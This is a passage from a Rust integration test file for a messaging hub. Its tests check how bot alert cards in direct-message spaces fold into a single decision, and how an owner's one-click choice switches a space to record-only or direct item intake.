    .expect("ingest human to_item msg")
    {
        InboundV2Outcome::StoredMessage { message_id, .. } => message_id,
        other => panic!("expected StoredMessage, got {other:?}"),
    };
    let acted_to_item = Replies::new()
        .to_item(
            &e.channels,
            &Plan {
                ws: e.ws.clone(),
                connection_id: e.delegated_conn_id.clone(),
                mode: spaces::Mode::Own,
                space_id: record_space_id,
                space_name: "Human Record Space".to_owned(),
                message_id: cm_to_item,
                external_id: human_to_item_loc
                    .platform_id
                    .as_ref()
                    .unwrap()
                    .as_str()
                    .to_owned(),
                thread_key: None,
                text: "顺手把这条转成事项".to_owned(),
                sender_account_id: None,
                sender_party_id: None,
                sender_name: "Ada".to_owned(),
                act: Act::Handoff,
                rule: None,
                participation_mode: steve_types::ParticipationMode::Active,
                trigger: None,
                burst_message_ids: Vec::new(),
                instant_intent: None,
            },
            "me",
        )
        .await
        .expect("to_item execution")
        .expect("to_item acted");
    let item_ti = acted_to_item.item_id.expect("to_item created item");
    assert!(
        e.store
            .read(|r| bindings_repo::get(r, &e.ws, &item_ti))
            .expect("check to_item binding")
            .is_none(),
        "no-ack to_item conversion must NOT bind a channel task"
    );
    assert!(e.delegated_fake.sent_messages().is_empty());
    assert!(
        e.delegated_fake
            .stored_message(&human_to_item_loc)
            .expect("stored to_item msg")
            .reactions
            .is_empty()
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn scenario_g0_bot_notice_fold_and_one_click_space_switches() {
    use steve_channel_api::{
        CardAction, CardHeader, CardTone, MemberRole, SemanticCard, SpaceMember,
    };
    use steve_store::channel_spaces::preferences;
    use steve_store::testkit::channels::inspect;

    let e = IsolatedHubEnv::start().await;
    let now = e.channels.now();
    let bound = e
        .channels
        .drivers()
        .get(&e.delegated_conn_id)
        .expect("delegated wire driver");
    let owner_member = PrincipalRef::human(DEFAULT_OWNER_ID, "Owner");

    let seed_bot_dm = |remote: &str, bot_id: &str, name: &str| {
        let bot_sender = PrincipalRef::bot(bot_id, name);
        e.delegated_fake.upsert_space(
            SpaceMetadata {
                space_id: RemoteSpaceId::from(remote),
                kind: SpaceKind::Direct,
                name: name.to_owned(),
                topic: None,
                avatar_url: None,
                avatar_asset_id: None,
                member_count: Some(2),
                human_member_count: Some(1),
                bot_member_count: Some(1),
                external_boundary: ExternalBoundary::InternalOnly,
                shared_space_key: None,
                archived: false,
                native_url: None,
            },
            vec![
                SpaceMember {
                    principal: owner_member.clone(),
                    role: MemberRole::Member,
                    joined_at: None,
                },
                SpaceMember {
                    principal: bot_sender.clone(),
                    role: MemberRole::Bot,
                    joined_at: None,
                },
            ],
            true,
        );
        let sid = e
            .store
            .write(|w| {
                channel_spaces::registration::create(
                    w,
                    &channel_spaces::registration::Space {
                        ws: &e.ws,
                        system: FakeChannel::SYSTEM,
                        connection: &e.delegated_conn_id,
                        kind: "dm",
                        external: remote,
                        name,
                        member_count: 2,
                        bot_count: Some(1),
                        membership_verified_conn: Some(&e.delegated_conn_id),
                        has_external: false,
                        disclosure: "private",
                        participation_mode: steve_types::ParticipationMode::Active,
                        platform: Some("example"),
                        now,
                    },
                )?;
                Ok::<_, StoreError>(
                    channel_spaces::rows::by_chat(w, &e.ws, remote)?
                        .into_iter()
                        .find(|s| s.connection_id == e.delegated_conn_id)
                        .expect("seeded DM")
                        .id,
                )
            })
            .expect("create bot DM space");
        (sid, bot_sender)
    };

    let make_card = |summary: &str, url: &str| {
        MessageContent::from_blocks(
            vec![ContentBlock::Card {
                card: SemanticCard {
                    header: Some(CardHeader {
                        title: "Notice".to_owned(),
                        subtitle: None,
                        tone: CardTone::Warn,
                    }),
                    body: vec![ContentBlock::Paragraph {
                        inlines: vec![InlineNode::text(summary)],
                    }],
                    fields: vec![],
                    actions: vec![CardAction::Link {
                        label: "Open".to_owned(),
                        url: url.to_owned(),
                    }],
                    footer: None,
                },
            }],
            Default::default(),
        )
    };

    let ingest_bot_card =
        |remote: &str, sender: &PrincipalRef, ev_id: &str, summary: &str, url: &str, at: i64| {
            let content = make_card(summary, url);
            let loc = e.delegated_fake.inject_message(
                remote,
                sender.clone(),
                ActorOrigin::Peer,
                content.clone(),
                None,
                None,
            );
            let channels = e.channels.clone();
            let ws = e.ws.clone();
            let bound_c = bound.clone();
            let ev_owned = ev_id.to_owned();
            let sender_c = sender.clone();
            async move {
                match inbound_v2::handle_envelope(
                    &channels,
                    &ws,
                    &bound_c,
                    InboundEnvelope {
                        event_id: EventId::new(ev_owned),
                        cursor: None,
                        occurred_at: TimestampMs::new(at),
                        time_precision_ms: 1,
                        received_at: TimestampMs::new(at),
                        payload: InboundEvent::MessageCreated(
                            steve_channel_api::MessageCreatedEvent {
                                locator: loc,
                                thread_id: None,
                                root_locator: None,
                                reply_to: None,
                                sender: sender_c,
                                actor_origin: ActorOrigin::Peer,
                                content,
                                created_at: TimestampMs::new(at),
                                edited_at: None,
                                mentions_self: false,
                                is_backfill: false,
                                deleted: None,
                                reactions: Vec::new(),
                            },
                        ),
                    },
                )
                .await
                .expect("ingest card")
                {
                    InboundV2Outcome::StoredMessage { message_id, .. } => message_id,
                    other => panic!("expected StoredMessage, got {other:?}"),
                }
            }
        };

    // 1. Two structurally matching cards in Bot DM #1 fold into ONE itemless decision card.
    let (dm_1, bot_1) = seed_bot_dm("dm_fold_e2e_1", "bot_fold_1", "AlertBot");
    let cm_1 = ingest_bot_card(
        "dm_fold_e2e_1",
        &bot_1,
        "ev_fold_1",
        "Disk high on node-1",
        "https://example.invalid/alerts/201",
        now,
    )
    .await;
    let sig_1 = inspect::signals::signal_outcome_work_item_id(&e.store, &cm_1).unwrap();
    assert!(sig_1[1].is_null(), "bot card 1 must open itemless proposal");

    let cm_2 = ingest_bot_card(
        "dm_fold_e2e_1",
        &bot_1,
        "ev_fold_2",
        "Memory pressure on node-2",
        "https://example.invalid/alerts/202",
        now + 5_000,
    )
    .await;
    let sig_2 = inspect::signals::signal_outcome_work_item_id(&e.store, &cm_2).unwrap();
    assert!(
        sig_2[1].is_null(),
        "folded bot card 2 must not pre-create item"
    );
    assert!(e.store.items().all(&e.ws).unwrap().is_empty());

    let open_1 = e.store.decisions().open(&e.ws).unwrap();
    assert_eq!(open_1.len(), 1, "folded cards must share 1 open decision");
    let dec_1 = &open_1[0];
    assert_eq!(dec_1.subject_type, steve_types::ITEM_PROPOSAL_SUBJECT_TYPE);
    assert_eq!(
        dec_1.options,
        vec![
            steve_types::ITEM_PROPOSAL_CHOICE_CREATE,
            steve_types::ITEM_PROPOSAL_CHOICE_DISMISS,
            steve_channels::item_source::OPTION_SPACE_RECORD_ONLY,
            steve_channels::item_source::OPTION_SPACE_DIRECT_ITEMS,
        ]
    );
    let folded = dec_1
        .question_template
        .as_ref()
        .and_then(steve_types::DecisionPrompt::item_proposal)
        .expect("ItemProposal payload");
    assert_eq!(folded.total_count, 2);
    assert_eq!(folded.recent.len(), 2);

    // 2. Owner clicks `channel.space_record_only` -> ZERO items created, proposal superseded,
    //    `participation_mode = record`, next card only records.
    let (st_rec, body_rec) = e
        .call(
            "POST",
            &format!("/api/decisions/{}", dec_1.id),
            Some(json!({"choice": steve_channels::item_source::OPTION_SPACE_RECORD_ONLY})),
        )
        .await;
    assert_eq!(st_rec, 200, "space_record_only failed: {body_rec}");
    tokio::time::sleep(Duration::from_millis(80)).await;
    assert_eq!(
        e.store
            .read(|r| preferences::settings(r, &dm_1))
            .unwrap()
            .expect("dm_1 settings")
            .participation_mode,
        steve_types::ParticipationMode::Record
    );
    assert!(e.store.items().all(&e.ws).unwrap().is_empty());
    assert_eq!(
        e.store.decisions().get(&dec_1.id).unwrap().unwrap().status,
        steve_types::DecisionStatus::Resolved
    );
    let prp_1 = e
        .store
        .read(|r| steve_store::item_proposal_repo::by_decision(r, &e.ws, &dec_1.id))
        .unwrap()
        .expect("proposal row 1");
    assert_eq!(prp_1.status, steve_store::ProposalStatus::Dismissed);

    let cm_3 = ingest_bot_card(
        "dm_fold_e2e_1",
        &bot_1,
        "ev_fold_3",
        "Another alert after record-only switch",
        "https://example.invalid/alerts/203",
        now + 10_000,
    )
    .await;
    let sig_3 = inspect::signals::signal_outcome_work_item_id(&e.store, &cm_3).unwrap();
    assert!(
        sig_3[1].is_null(),
        "after dm_record_only, subsequent cards must only be recorded: {sig_3:?}"
    );
    assert!(e.store.decisions().open(&e.ws).unwrap().is_empty());

    // 3. In Bot DM #2, owner clicks `channel.dm_direct_items` -> sets `item_intake = direct`
    //    and materializes the item silently.
    let (dm_2, bot_2) = seed_bot_dm("dm_fold_e2e_2", "bot_fold_2", "DeployBot");
    let cm_4 = ingest_bot_card(
        "dm_fold_e2e_2",
        &bot_2,
        "ev_fold_4",
        "Deploy pipeline ready",
        "https://example.invalid/deploys/301",
        now + 15_000,
    )
    .await;
    let sig_4 = inspect::signals::signal_outcome_work_item_id(&e.store, &cm_4).unwrap();
    assert!(
        sig_4[1].is_null(),
        "initial DM 2 card must open itemless proposal"
    );
    let dec_2 = e
        .store
        .decisions()
        .open(&e.ws)
        .unwrap()
        .into_iter()
        .find(|d| d.subject_type == steve_types::ITEM_PROPOSAL_SUBJECT_TYPE)
        .expect("open decision 2");

    let (st_item, body_item) = e
        .call(
            "POST",
            &format!("/api/decisions/{}", dec_2.id),
            Some(json!({"choice": steve_channels::item_source::OPTION_SPACE_DIRECT_ITEMS})),
        )
        .await;
    assert_eq!(st_item, 200, "space_direct_items failed: {body_item}");
    tokio::time::sleep(Duration::from_millis(80)).await;
    assert_eq!(
        e.store
            .read(|r| preferences::settings(r, &dm_2))
            .unwrap()
            .map(|s| s.item_intake),
        Some(steve_types::ItemIntakeMode::Direct)
    );
    let prp_2 = e
        .store
        .read(|r| steve_store::item_proposal_repo::by_decision(r, &e.ws, &dec_2.id))
        .unwrap()
        .expect("proposal row 2");
    assert_eq!(prp_2.status, steve_store::ProposalStatus::Created);
    assert!(prp_2.item_id.is_some());
    assert!(e.delegated_fake.sent_messages().is_empty());
}
